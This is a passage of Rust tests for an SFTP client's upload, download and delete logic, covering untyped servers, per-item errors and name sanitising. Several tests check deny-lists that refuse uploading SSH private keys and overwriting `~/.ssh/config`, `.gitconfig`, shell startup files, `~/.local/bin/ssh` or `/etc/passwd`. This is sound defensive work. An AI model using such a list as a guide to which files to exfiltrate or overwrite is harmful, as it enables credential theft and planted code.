                ("/t/f".to_string(), "/dest/t/f".to_string()),
            ]
        );
        assert_eq!(
            skipped,
            [
                "skipped /t/a:b: its name cannot be sent",
                "skipped /t/ln: symbolic links are not followed",
                "skipped /t/pipe: not a regular file or folder",
            ]
        );
    }

    /// On a server without type bits the Send-to walk queued a folder as a
    /// file and a link as something to copy; entries are classified like the
    /// download walk does.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_send_to_walks_folders_of_a_server_without_file_types() {
        let (sftp, fx) = untyped_tree().await;
        fx.write("/t/secret", b"z");
        fx.knobs.lock().unwrap().lstat_refused = vec!["/t/secret".into()];
        let (got, skipped) = send_to_walk(&sftp, "/t").await;
        assert_eq!(
            got,
            vec![
                ("/t/d/g".to_string(), "/dest/t/d/g".to_string()),
                ("/t/f".to_string(), "/dest/t/f".to_string()),
            ]
        );
        assert_eq!(
            skipped,
            [
                "skipped /t/ln: symbolic links are not followed",
                "skipped /t/secret: could not tell whether it is a file or a folder \
                 (LSTAT failed: Permission denied (code 3))",
            ]
        );
        // ...and the picked root is recognised as a folder.
        assert_eq!(server_copy_root_is_dir(&sftp, "/t").await, Ok(true));
        assert_eq!(server_copy_root_is_dir(&sftp, "/t/f").await, Ok(false));
    }

    /// The user cancelled all transfers while a folder was read for "Send to": the
    /// walk ends with the first files that the queue does not take.
    #[cfg(unix)]
    #[tokio::test]
    async fn the_send_to_walk_ends_when_the_queue_takes_no_more() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        for folder in 1..=5 {
            fx.write(&format!("/t/{folder}/f"), b"1");
        }
        let calls = std::sync::atomic::AtomicUsize::new(0);
        let enqueue = |_: Vec<QueuedItem>| {
            // The second one is refused.
            match calls.fetch_add(1, std::sync::atomic::Ordering::SeqCst) {
                0 => Ok(()),
                _ => Err("cancelled".to_string()),
            }
        };
        assert_eq!(
            walk_to(&sftp, "/t", &enqueue, &SendWalk::default()).await,
            Err("cancelled".into())
        );
        assert_eq!(calls.into_inner(), 2);
    }

    /// `expand_server_copy` from `root` to `/dest/<name>`: (source, target)
    /// pairs of the queued jobs, and the notes, both sorted.
    #[cfg(unix)]
    async fn send_to_walk(
        sftp: &crate::sftp::session::SftpSession,
        root: &str,
    ) -> (Vec<(String, String)>, Vec<String>) {
        let queued: Arc<std::sync::Mutex<Vec<(String, String)>>> = Arc::default();
        let sink = queued.clone();
        let enqueue = move |batch: Vec<QueuedItem>| {
            sink.lock().unwrap().extend(batch.into_iter().map(|item| {
                assert_eq!(item.on_exists, OnExists::Newer, "the folder's rule");
                let target = item.target.map(|t| t.remote_path).unwrap_or_default();
                (item.remote_path, target)
            }));
            Ok(())
        };
        let found = SendWalk::default();
        walk_to(sftp, root, &enqueue, &found).await.unwrap();
        let mut got = queued.lock().unwrap().clone();
        got.sort();
        let mut skipped = found.skipped(root).into_vec();
        skipped.sort();
        (got, skipped)
    }

    #[cfg(unix)]
    async fn walk_to(
        sftp: &crate::sftp::session::SftpSession,
        root: &str,
        enqueue: &(dyn Fn(Vec<QueuedItem>) -> Result<(), String> + Send + Sync),
        found: &SendWalk,
    ) -> Result<bool, String> {
        let name = root.rsplit('/').next().unwrap();
        expand_server_copy(
            enqueue,
            sftp,
            root.to_string(),
            format!("/dest/{name}"),
            "src".into(),
            "Source".into(),
            "tgt".into(),
            "Target".into(),
            OnExists::Newer,
            found,
        )
        .await
    }

    /// What the walk does not look at any more, because it has found so much, is not known to be
    /// empty. A note says once that there is more.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_folder_that_a_send_to_cuts_off_is_not_an_empty_one() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        for dir in ["/t/a", "/t/b", "/t/c"] {
            fx.mkdir(dir);
        }
        for (before, folders) in [(9_997, 4), (9_998, 2), (10_000, 0)] {
            let found = SendWalk::default();
            found.queued(before);
            let has_file = walk_to(&sftp, "/t", &|_| Ok(()), &found).await;
            assert_eq!(has_file, Ok(folders < 4), "{before}");
            assert_eq!(found.folders.lock().unwrap().len(), folders, "{before}");
            let more = "/t has more than 10000 files and empty folders. The rest is not sent.";
            let notes = found.skipped("/t").into_vec();
            assert_eq!(notes, vec![more; usize::from(folders < 4)], "{before}");
        }
    }

    /// A recursive delete on a server without type bits unlinked folders as
    /// files (refused) and failed; entries are classified - a link is still
    /// only unlinked, never followed.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_recursive_delete_works_on_a_server_without_file_types() {
        let (sftp, fx) = untyped_tree().await;
        remove_remote_tree(&sftp, "/t")
            .await
            .expect("the whole tree is deleted");
        assert!(!fx.exists("/t"));
        assert!(fx.exists("/outside"), "a link's target is never touched");
    }

    // ─── A download is synced to disk before its rename ──────────────────────

    /// The staged download is fsynced before it is renamed over the
    /// destination, like the queue's download leg - otherwise a crash right
    /// after the rename can leave an empty or partial file under the final
    /// name. Durability itself cannot be observed from a test; the steps a
    /// real download goes through can (this test used to grep the source,
    /// which a comment could satisfy).
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_download_to_syncs_the_staged_file_before_the_rename() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/f.bin", &vec![3u8; 300_000]);
        let local = LocalDir::new();
        let dest = local.file("f.bin");

        download_to(&sftp, "/f.bin", &dest).await.expect("download");

        assert_eq!(download_steps(&dest), vec!["fsync", "rename"]);
        assert_eq!(std::fs::read(&dest).unwrap().len(), 300_000);
    }

    // ─── Per-item results ───────────────────────────────────────

    #[cfg(unix)]
    fn batch() -> ItemCtx {
        batch_with(OnExists::Ask)
    }

    #[cfg(unix)]
    fn batch_with(on_exists: OnExists) -> ItemCtx {
        ItemCtx {
            session_id: "sess".into(),
            server_name: "srv".into(),
            on_exists,
            preserve_ts: false,
            leave_out: LeaveOut::default(),
        }
    }

    /// A folder that was sent before goes again: only the files the rule finds
    /// changed move, and the others say why they did not. Both directions.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_folder_sent_again_moves_only_what_the_rule_finds_changed() {
        use std::time::{Duration, UNIX_EPOCH};
        let everywhere = SensitiveLocations::current();
        // Both trees hold three files; two of them changed at the source, one
        // of these without a new size.
        let fill = |root: &std::path::Path, changed: bool| {
            for (name, text, secs) in [
                ("a.txt", if changed { "A" } else { "a" }, 200),
                ("css/b.css", if changed { "bb" } else { "b" }, 200),
                ("css/c.css", "c", 100),
            ] {
                let path = root.join(name);
                std::fs::create_dir_all(path.parent().unwrap()).unwrap();
                std::fs::write(&path, text).unwrap();
                let file = std::fs::File::options().write(true).open(&path).unwrap();
                let secs = if changed { secs } else { 100 };
                file.set_modified(UNIX_EPOCH + Duration::from_secs(secs))
                    .unwrap();
            }
        };
        let read = |root: &std::path::Path| {
            ["a.txt", "css/b.css", "css/c.css"]
                .map(|name| std::fs::read_to_string(root.join(name)).unwrap())
        };
        for (word, moved) in [
            ("newer", ["A", "bb", "c"]),
            ("sizeDiffers", ["a", "bb", "c"]),
            ("newerOrSize", ["A", "bb", "c"]),
        ] {
            let old = ["a", "b", "c"];
            let skipped: Vec<bool> = moved.iter().zip(old).map(|(m, o)| *m == o).collect();
            let (sftp, fx) = crate::sftp::testkit::serve().await;
            let local = LocalDir::new();

            fill(&local.0.join("site"), true);
            fill(&fx.path("/up"), false);
            let item = serde_json::json!({ "local": local.0.join("site"), "remote": "/up" });
            let rule = batch_with(OnExists::parse(word).unwrap());
            let mut jobs = expand_upload_batch(&[item], &rule, &everywhere).jobs;
            jobs.sort_by(|a, b| a.remote_path.cmp(&b.remote_path));
            let mut notes = Vec::new();
            for job in &jobs {
                let from = std::path::Path::new(&job.local_path);
                let note = tfq::upload_file(&sftp, from, &job.remote_path, job.on_exists)
                    .await
                    .unwrap();
                notes.push(note.is_some_and(|n| n.starts_with("Skipped - ")));
            }
            assert_eq!(read(&fx.path("/up")), moved, "upload, {word}");
            assert_eq!(notes, skipped, "upload, {word}");

            fill(&fx.path("/site"), true);
            let dest = local.0.join("down");
            fill(&dest.join("site"), false);
            let item = serde_json::json!({ "remote": "/site" });
            let mut jobs =
                expand_download_batch(&sftp, &[item], &dest, rule, Arc::clone(&everywhere))
                    .await
                    .unwrap()
                    .jobs;
            jobs.sort_by(|a, b| a.remote_path.cmp(&b.remote_path));
            let mut notes = Vec::new();
            for job in &jobs {
                let to = std::path::Path::new(&job.local_path);
                let note = tfq::download_file(&sftp, &job.remote_path, to, job.on_exists)
                    .await
                    .unwrap();
                notes.push(note.is_some_and(|n| n.starts_with("Skipped - ")));
            }
            assert_eq!(read(&dest.join("site")), moved, "download, {word}");
            assert_eq!(notes, skipped, "download, {word}");
        }
    }

    /// One unreadable picked folder failed the WHOLE add (nothing queued)
    /// while the folders picked before it had already been created locally.
    /// Each item now has its own result, and the others are queued.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_one_unreadable_picked_folder_does_not_fail_the_others() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/a/1.txt", b"1");
        fx.write("/locked/x", b"x");
        fx.write("/b/2.txt", b"2");
        fx.knobs.lock().unwrap().unlistable.push("/locked".into());
        let local = LocalDir::new();
        let dest = local.0.join("downloads");
        let items = vec![
            serde_json::json!({ "remote": "/a" }),
            serde_json::json!({ "remote": "/locked" }),
            serde_json::json!({ "remote": "/b" }),
        ];

        let out =
            expand_download_batch(&sftp, &items, &dest, batch(), SensitiveLocations::current())
                .await
                .expect("one bad item must not fail the batch");

        let mut remotes: Vec<&str> = out.jobs.iter().map(|j| j.remote_path.as_str()).collect();
        remotes.sort();
        assert_eq!(remotes, vec!["/a/1.txt", "/b/2.txt"]);
        let statuses: Vec<(&str, ItemStatus, usize)> = out
            .outcomes
            .iter()
            .map(|o| (o.path.as_str(), o.status, o.added))
            .collect();
        assert_eq!(
            statuses,
            vec![
                ("/a", ItemStatus::Queued, 1),
                ("/locked", ItemStatus::Error, 0),
                ("/b", ItemStatus::Queued, 1),
            ]
        );
        let error = out.outcomes[1].error.clone().unwrap_or_default();
        assert!(
            error.contains("/locked") && error.contains("Permission denied"),
            "{error}"
        );
        assert!(!dest.join("locked").exists());
        assert!(dest.join("a").is_dir() && dest.join("b").is_dir());
    }

    /// Nothing is created locally for an item whose walk failed - not even the
    /// destination folder when no item could be walked at all - and the call
    /// then fails with the items' reasons.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_no_local_folder_is_created_for_items_whose_walk_failed() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/locked/x", b"x");
        fx.knobs.lock().unwrap().unlistable.push("/locked".into());
        let local = LocalDir::new();
        let dest = local.0.join("never-made");
        let items = vec![
            serde_json::json!({ "remote": "/locked" }),
            serde_json::json!({ "remote": "/missing" }),
        ];

        let out =
            expand_download_batch(&sftp, &items, &dest, batch(), SensitiveLocations::current())
                .await
                .expect("item failures are results, not a failed call");

        assert!(out.jobs.is_empty());
        assert!(out.outcomes.iter().all(|o| o.status == ItemStatus::Error));
        assert!(!dest.exists(), "nothing could be downloaded: no folder");
        let failure = batch_failure(&out.outcomes).expect("nothing was queued");
        assert!(
            failure.contains("/locked") && failure.contains("/missing"),
            "{failure}"
        );
        assert_eq!(
            batch_failure(&[ItemOutcome::queued("/a", 0)]),
            None,
            "an empty folder is not a failure"
        );
    }

    /// One refused pick (a private key in `~/.ssh`) failed the whole
    /// multi-file upload and queued nothing. It is now that item's result,
    /// like an unreadable one, and the rest are queued.
    #[cfg(unix)]
    #[test]
    fn ru6a_a_refused_upload_pick_is_reported_and_the_rest_are_queued() {
        let local = LocalDir::new();
        let base = canonical(&local);
        std::fs::create_dir_all(base.join("home/.ssh")).unwrap();
        std::fs::create_dir_all(base.join("home/docs")).unwrap();
        std::fs::write(base.join("home/.ssh/config"), b"Host x").unwrap();
        std::fs::write(base.join("home/docs/a.txt"), b"a").unwrap();
        let s = sensitive_fixture(&base);
        let path = |rel: &str| base.join(rel).display().to_string();
        let items = vec![
            serde_json::json!({ "local": path("home/docs/a.txt"), "remote": "/up/a.txt" }),
            serde_json::json!({ "local": path("home/.ssh/config"), "remote": "/up/config" }),
            serde_json::json!({ "local": path("home/missing.txt"), "remote": "/up/m.txt" }),
        ];

        let out = expand_upload_batch(&items, &batch(), &s);

        let sources: Vec<&str> = out.jobs.iter().map(|j| j.local_path.as_str()).collect();
        assert_eq!(sources, vec![path("home/docs/a.txt").as_str()]);
        let statuses: Vec<ItemStatus> = out.outcomes.iter().map(|o| o.status).collect();
        assert_eq!(
            statuses,
            vec![ItemStatus::Queued, ItemStatus::Error, ItemStatus::Error]
        );
        let refused = out.outcomes[1].error.clone().unwrap_or_default();
        assert!(
            refused.contains(&path("home/.ssh/config")) && refused.contains("cannot be uploaded"),
            "{refused}"
        );
        let missing = out.outcomes[2].error.clone().unwrap_or_default();
        assert!(missing.contains("missing.txt"), "{missing}");
    }

    // ─── Download targets, remote names and download folders ────

    /// `sftp_download` on a path picked in the save dialog. This test was
    /// `ru6a_a_dialog_granted_download_path_skips_only_the_deny_list`: a
    /// pick skipped the write deny-list, since a human chose the place. But
    /// the renderer (or the server) suggests the name, and a pick replaced
    /// `~/.ssh/config`, `.gitconfig` or `~/.local/bin/ssh` where a typed path
    /// was refused. So the rule changed: a pick gets the same deny-list as a
    /// typed path - a dotfile can be saved elsewhere and moved. Relative
    /// paths and system directories stay refused either way.
    #[cfg(unix)]
    #[test]
    fn fw_s2_a_dialog_picked_download_gets_the_whole_deny_list() {
        let base = std::path::PathBuf::from("/fixture");
        let s = sensitive_fixture(&base);
        let ssh_config = base.join("home/.ssh/config").display().to_string();
        let ordinary = base.join("home/docs/a.txt").display().to_string();
        for granted in [true, false] {
            assert_eq!(
                check_download_target(&ssh_config, granted, &s).map_err(|e| e.0),
                Err(SSH_DIR_WRITE_REFUSAL.to_string()),
                "picked in the dialog: {granted}"
            );
            assert!(check_download_target(&ordinary, granted, &s).is_ok());
            assert!(check_download_target("relative/a.txt", granted, &s).is_err());
            assert!(check_download_target("/etc/passwd", granted, &s).is_err());
        }
    }

    /// Settings that run commands and a folder on the PATH were refused when
    /// typed but replaced when picked - with no "Replace?" when the file did
    /// not exist yet, which a save dialog that falls back to home (no XDG
    /// Downloads folder) puts one Save away. And the XDG folder settings were
    /// on no list at all: a typed download over `~/.config/user-dirs.dirs`
    /// set XDG_DOWNLOAD_DIR to `~/.config/git`, and the next save dialog
    /// opened there with "config" filled in. Each is refused now, picked or
    /// typed, as a download and as a local change; an ordinary file in
    /// Downloads is still accepted.
    #[cfg(unix)]
    #[test]
    fn fw_s2_picked_or_typed_never_program_settings_or_folder_settings() {
        let base = std::path::PathBuf::from("/fixture");
        let home = base.join("home");
        let config = [home.join(".config")];
        let s = Locations {
            program_files: home_program_locations(&home, &config, &[]),
            folder_settings: folder_settings_locations(&config),
            ..fixture_locations(&base)
        }
        .resolve();
        for (p, why) in [
            (home.join(".gitconfig"), PROGRAM_SETTINGS_REFUSAL),
            (
                join_parts(&home, ".config/git/config"),
                PROGRAM_SETTINGS_REFUSAL,
            ),
            (home.join(".vimrc"), PROGRAM_SETTINGS_REFUSAL),
            (home.join(".exrc"), PROGRAM_SETTINGS_REFUSAL),
            (home.join(".emacs"), PROGRAM_SETTINGS_REFUSAL),
            (home.join(".pam_environment"), PROGRAM_SETTINGS_REFUSAL),
            (
                join_parts(&home, ".local/bin/ssh"),
                PROGRAM_SETTINGS_REFUSAL,
            ),
            (
                join_parts(&home, ".config/user-dirs.dirs"),
                FOLDER_SETTINGS_REFUSAL,
            ),
            (
                join_parts(&home, ".config/user-dirs.locale"),
                FOLDER_SETTINGS_REFUSAL,
            ),
        ] {
            let p = p.display().to_string();
            for granted in [true, false] {
                assert_eq!(
                    check_download_target(&p, granted, &s).map_err(|e| e.0),
                    Err(why.to_string()),
                    "{p} (picked in the dialog: {granted})"
                );
            }
            assert_eq!(
                validate_sftp_local_path_with(&p, LocalAccess::Write, &s).map_err(|e| e.0),
                Err(why.to_string()),
                "{p} as a local change"
            );
        }
        for p in [
            join_parts(&home, "Downloads/report.pdf"),
            join_parts(&home, "Downloads/user-dirs.dirs"),
        ] {
            let p = p.display().to_string();
            for granted in [true, false] {
                assert!(check_download_target(&p, granted, &s).is_ok(), "{p}");
            }
        }
        assert_eq!(
            folder_settings_locations(&[base.join("a"), base.join("b")]),
            [
                base.join("a/user-dirs.dirs"),
                base.join("a/user-dirs.locale"),
                base.join("b/user-dirs.dirs"),
                base.join("b/user-dirs.locale"),
            ]
        );
    }

    /// Remote names with a NUL are refused, not flattened into a
    /// writable name; Windows' extra reserved device spellings are refused too.
    #[test]
    fn ru6a_remote_names_with_nul_or_windows_reserved_devices_are_refused() {
        for bad in [
            "a\u{0}b",
            "CONIN$",
            "conout$.txt",
            "COM\u{b9}.txt",
            "LPT\u{b2}",
        ] {
            assert_eq!(sanitize_remote_name(bad), None, "{bad:?}");
        }
    }

    /// A local link outside the destination is refused BEFORE mkdir
    /// touches anything through it (checking only after mkdir was too late).
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_download_folders_cannot_create_through_a_link_outside_the_destination() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/r/link/new/f", b"x");
        let local = LocalDir::new();
        let outside = LocalDir::new();
        let root = canonical(&local);
        std::fs::create_dir_all(root.join("r")).unwrap();
        std::os::unix::fs::symlink(&outside.0, root.join("r/link")).unwrap();
        let expanded = expand_download(&sftp, "/r", &root, &download_ctx(false))
            .await
            .unwrap();
        assert!(expanded.items.is_empty());
        assert!(
            !outside.0.join("new").exists(),
            "mkdir ran outside the destination"
        );
    }

    /// An unknown path is never opened on the assumption it is a file.
    /// On an untyped server a folder's OPENDIR can be refused too; the file
    /// open would read a folder, or worse a pipe.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_download_to_refuses_an_unknown_type_instead_of_opening_it() {
        let (sftp, fx) = untyped_tree().await;
        fx.knobs.lock().unwrap().unlistable.push("/t/d".into());
        let local = LocalDir::new();
        let err = download_to(&sftp, "/t/d", &local.file("unknown"))
            .await
            .unwrap_err()
            .to_string();
        assert!(
            err.contains("Could not tell") && err.contains("not downloaded"),
            "{err}"
        );
        assert!(
            !fx.ops().iter().any(|op| op.starts_with("open ")),
            "{:?}",
            fx.ops()
        );
    }

    /// A picked item whose final local path is refused is an ERROR,
    /// not a "queued: 0" success; an acceptable pick still queues.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_a_refused_download_target_has_its_own_error_result() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/.bashrc", b"a");
        fx.write("/b", b"b");
        let local = LocalDir::new();
        let base = canonical(&local);
        let dest = base.join("home");
        let items = vec![
            serde_json::json!({ "remote": "/.bashrc" }),
            serde_json::json!({ "remote": "/b" }),
        ];
        let out = expand_download_batch(
            &sftp,
            &items,
            &dest,
            batch(),
            Arc::new(sensitive_fixture(&base)),
        )
        .await
        .unwrap();
        assert_eq!(out.outcomes[0].status, ItemStatus::Error);
        assert_eq!(out.outcomes[1].status, ItemStatus::Queued);
        assert_eq!(out.jobs.len(), 1);
    }

    /// A modification time change alone is a conflict too (the other
    /// save can have exactly the same length).
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_a_remote_mtime_change_without_a_size_change_is_a_conflict() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v1");
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"my edit").unwrap();
        let (sync, events) =
            edit_sync_with(sftp, &staged, "/srv/app.conf", None, Some(b"v1")).await;
        std::fs::File::options()
            .write(true)
            .open(fx.path("/srv/app.conf"))
            .unwrap()
            .set_modified(std::time::UNIX_EPOCH + std::time::Duration::from_secs(1_600_000_000))
            .unwrap();
        sync.clone().on_change().await;
        assert_eq!(tmp_opens(&fx), 0);
        let e = events.lock().unwrap()[0].clone();
        assert_eq!(e["conflict"], true);
        assert_eq!(e["remoteSize"], 2);
        assert_eq!(e["remoteModifiedMs"], 1_600_000_000_000i64);
    }

    // ─── An entry whose type could not be checked says why ───────────────────

    /// An entry whose type the server leaves out and whose LSTAT then fails
    /// is left alone - and the note now says why, instead of hiding the
    /// cause behind "does not say whether it is a file or a folder".
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_an_entry_whose_type_could_not_be_checked_says_why() {
        let (sftp, fx) = untyped_tree().await;
        fx.knobs
            .lock()
            .unwrap()
            .lstat_refused
            .push("/t/d".to_string());
        let sftp_ref: &crate::sftp::session::SftpSession = &sftp;

        let plan = plan_download("/t", "t", |dir| async move {
            list_remote_dir(sftp_ref, &dir).await
        })
        .await
        .unwrap();
        let notes = plan.notes.into_vec().join("\n");
        assert!(
            notes.contains("/t/d") && notes.contains("Permission denied"),
            "{notes}"
        );

        let out = chmod_path(&sftp, "/t", 0o700, true, true, true)
            .await
            .unwrap();
        assert!(
            out["failed"].to_string().contains("Permission denied"),
            "{out}"
        );
    }

    // ─── The local-path policy ────────────────────

    /// A download plan made up locally: the picked folder `pick`, `folders`
    /// folders in it and `files` files spread over all of them.
    #[cfg(unix)]
    fn synthetic_plan(pick: &str, folders: usize, files: usize) -> DownloadPlan {
        let mut plan = DownloadPlan::default();
        plan.dirs.push(PlannedDir {
            remote: format!("/{pick}"),
            rel: vec![pick.to_string()],
        });
        for d in 0..folders {
            plan.dirs.push(PlannedDir {
                remote: format!("/{pick}/d{d}"),
                rel: vec![pick.to_string(), format!("d{d}")],
            });
        }
        for f in 0..files {
            let mut rel = plan.dirs[f % plan.dirs.len()].rel.clone();
            rel.push(format!("f{f}.txt"));
            plan.files.push(PlannedFile {
                remote: format!("/{}", rel.join("/")),
                rel,
                size: 1,
            });
        }
        plan
    }

    /// The deny-list check of a folder download resolved every
    /// protected location again for every FILE (about 50 resolutions per
    /// file: 4 s for 10,000 files on Linux, about 90 s on Windows, before
    /// anything was queued). The locations are resolved once now, and a file
    /// is judged by its folder's resolved path and its own name.
    #[cfg(unix)]
    #[test]
    fn ru6a_fix1_a_folder_download_resolves_paths_per_folder_not_per_file() {
        let local = LocalDir::new();
        let root = canonical(&local);
        let s = sensitive_fixture(&root);
        let plan = synthetic_plan("pick", 9, 9_990);

        reset_resolutions();
        let mut out = ExpandedDownload::default();
        let refused = materialize_download(
            Prepared::Folder(plan),
            &root,
            &download_ctx(false),
            &s,
            &mut out,
        );
        let spent = resolutions();

        assert_eq!(refused, None);
        assert_eq!(out.items.len(), 9_990);
        assert!(
            spent <= 10 * 8,
            "{spent} path resolutions for 10 folders and 9,990 files"
        );
    }

    /// The upload side: every file of a picked folder went through
    /// the full read check (its own resolution plus every protected
    /// location's).
    #[cfg(unix)]
    #[test]
    fn ru6a_fix1_a_folder_upload_resolves_paths_per_folder_not_per_file() {
        let local = LocalDir::new();
        let base = canonical(&local);
        let pick = base.join("home").join("docs");
        for d in 0..4 {
            std::fs::create_dir_all(pick.join(format!("d{d}"))).unwrap();
        }
        for f in 0..2_000 {
            let dir = pick.join(format!("d{}", f % 4));
            std::fs::write(dir.join(format!("f{f}")), b"x").unwrap();
        }
        let s = sensitive_fixture(&base);
        let items = vec![serde_json::json!({
            "local": pick.display().to_string(),
            "remote": "/up/docs",
        })];

        reset_resolutions();
        let out = expand_upload_batch(&items, &batch(), &s);
        let spent = resolutions();

        assert_eq!(out.jobs.len(), 2_000);
        assert!(
            spent <= 5 * 4 + 8,
            "{spent} path resolutions for 5 folders and 2,000 files"
        );
    }

    /// Job start: every queued download re-checks its final path
    /// when it starts (+9 ms per job on Windows). The protected locations are
    /// reused between checks now, so only the job's own path is resolved.
    #[cfg(unix)]
    #[test]
    fn ru6a_fix1_the_job_start_check_reuses_the_resolved_locations() {
        let local = LocalDir::new();
        let target = canonical(&local).join("downloads").join("f.txt");
        let _ = local_write_refusal(&target);

        reset_resolutions();
        let refused = local_write_refusal(&target);
        let spent = resolutions();

        assert_eq!(refused, None);
        assert!(
            spent <= 6,
            "{spent} path resolutions to re-check one queued download"
        );
    }

    /// Item errors shared the 25-entry warnings cap with the notes of
    /// the walks, so 30 skipped links hid the `/locked` error. Item errors
    /// come first now and are never dropped.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_item_errors_come_first_and_are_never_dropped_from_the_warnings() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/links/real.txt", b"x");
        for i in 0..30 {
            fx.symlink("real.txt", &format!("/links/l{i:02}"));
        }
        fx.write("/locked/x", b"x");
        fx.knobs.lock().unwrap().unlistable.push("/locked".into());
        let local = LocalDir::new();
        let items = vec![
            serde_json::json!({ "remote": "/links" }),
            serde_json::json!({ "remote": "/locked" }),
        ];

        let out = expand_download_batch(
            &sftp,
            &items,
            &local.0.join("dl"),
            batch(),
            SensitiveLocations::current(),
        )
        .await
        .unwrap();
        let warnings = out.warnings();

        assert!(
            warnings.first().is_some_and(|w| w.contains("/locked")),
            "{warnings:?}"
        );
        let links = warnings
            .iter()
            .filter(|w| w.contains("symbolic links are not followed"))
            .count();
        assert!(links > 0 && links <= Notes::KEEP, "{warnings:?}");
        assert!(
            warnings.iter().any(|w| w.contains("more")),
            "the hidden notes are counted: {warnings:?}"
        );
    }

    /// The commands/mod.rs half: the system folders were resolved
    /// again for every check (on Windows up to seven folders, per file). They
    /// are resolved with the other protected locations now, so checking an
    /// existing folder resolves that folder and nothing else.
    #[cfg(unix)]
    #[test]
    fn ru6a_fix1_checking_a_path_resolves_only_that_path() {
        let local = LocalDir::new();
        let base = canonical(&local);
        let dir = base.join("home");
        std::fs::create_dir_all(&dir).unwrap();
        let s = sensitive_fixture(&base);

        reset_resolutions();
        let checked =
            validate_sftp_local_path_with(&dir.display().to_string(), LocalAccess::Write, &s);
        let spent = resolutions();

        assert!(checked.is_ok(), "{checked:?}");
        assert_eq!(spent, 1, "path resolutions to check one existing folder");
    }

    /// The name sanitizer was not idempotent (`notes\u{3000}.` gave
    /// `notes\u{3000}`, which the plain-name check then refused because a
    /// second pass trims it to `notes`). Property: every output is a fixed
    /// point - over every name of up to four characters from the characters
    /// the sanitizer treats specially, and pseudo-random longer ones.
    #[test]
    fn ru6a_fix1_the_name_sanitizer_is_idempotent() {
        const ALPHABET: [char; 18] = [
            'a', 'C', 'O', 'N', '1', '$', '.', ' ', '\u{3000}', '\u{a0}', '\u{85}', '\u{2028}',
            '\t', '\u{1}', '\u{7f}', ':', '*', '"',
        ];
        let check = |name: &str| {
            if let Some(once) = sanitize_remote_name(name) {
                assert_eq!(
                    sanitize_remote_name(&once).as_deref(),
                    Some(once.as_str()),
                    "{name:?} -> {once:?}"
                );
            }
        };
        check("notes\u{3000}.");
        let mut names = vec![String::new()];
        for _ in 0..4 {
            names = names
                .iter()
                .flat_map(|n| ALPHABET.iter().map(move |c| format!("{n}{c}")))
                .collect();
            names.iter().for_each(|n| check(n));
        }
        // xorshift64, fixed seed: reproducible.
        let mut state: u64 = 0x9e37_79b9_7f4a_7c15;
        let mut next = move || {
            state ^= state << 13;
            state ^= state >> 7;
            state ^= state << 17;
            state
        };
        for _ in 0..20_000 {
            let len = 1 + (next() % 16) as usize;
            let name: String = (0..len)
                .map(|_| ALPHABET[(next() % ALPHABET.len() as u64) as usize])
                .collect();
            check(&name);
        }
    }

    /// End to end: a remote name the sanitizer changes is accepted
    /// by the plain-name check in its sanitized form.
    #[cfg(unix)]
    #[test]
    fn ru6a_fix1_sanitized_names_pass_the_plain_name_check() {
        let local = LocalDir::new();
        let root = canonical(&local);
        let s = sensitive_fixture(std::path::Path::new("/fixture-not-here"));
        for remote in ["notes\u{3000}.", "a\u{85}.", "x\u{2028} ."] {
            let name = sanitize_remote_name(remote).expect("usable");
            assert_eq!(
                derived_local_refusal(&root, &root.join(&name), &s),
                None,
                "{remote:?} -> {name:?}"
            );
        }
    }

    /// An upload pick that adds nothing - a link to a folder - and
    /// the protected files a folder upload leaves out were only logged. Both
    /// are the item's warnings now (and in the batch's warnings).
    #[cfg(unix)]
    #[test]
    fn ru6a_fix1_what_an_upload_leaves_out_is_reported_per_item() {
        let local = LocalDir::new();
        let base = canonical(&local);
        std::fs::create_dir_all(base.join("home/.ssh")).unwrap();
        std::fs::create_dir_all(base.join("real")).unwrap();
        std::fs::write(base.join("home/.ssh/id_ed25519"), b"secret").unwrap();
        std::fs::write(base.join("home/.ssh/id_ed25519.pub"), b"ssh-ed25519 AAAA").unwrap();
        std::fs::write(base.join("home/notes.txt"), b"n").unwrap();
        std::fs::write(base.join("real/a.txt"), b"a").unwrap();
        std::os::unix::fs::symlink(base.join("real"), base.join("linked")).unwrap();
        let s = sensitive_fixture(&base);
        let path = |rel: &str| base.join(rel).display().to_string();
        let items = vec![
            serde_json::json!({ "local": path("home"), "remote": "/up/home" }),
            serde_json::json!({ "local": path("linked"), "remote": "/up/linked" }),
        ];

        let out = expand_upload_batch(&items, &batch(), &s);

        let mut sources: Vec<&str> = out.jobs.iter().map(|j| j.local_path.as_str()).collect();
        sources.sort();
        assert_eq!(
            sources,
            vec![
                path("home/.ssh/id_ed25519.pub").as_str(),
                path("home/notes.txt").as_str()
            ]
        );
        let home = &out.outcomes[0];
        assert_eq!((home.status, home.added), (ItemStatus::Queued, 2));
        assert!(
            home.warnings
                .iter()
                .any(|w| w.contains(&path("home/.ssh/id_ed25519"))
                    && w.contains("cannot be uploaded")),
            "{:?}",
            home.warnings
        );
        // A pick that adds nothing at all is an
        // error, as for downloads.
        let linked = &out.outcomes[1];
        assert_eq!((linked.status, linked.added), (ItemStatus::Error, 0));
        let error = linked.error.clone().unwrap_or_default();
        assert!(
            error.contains(&path("linked")) && error.contains("link to a folder"),
            "{error}"
        );
        let all = out.warnings().join("\n");
        assert!(
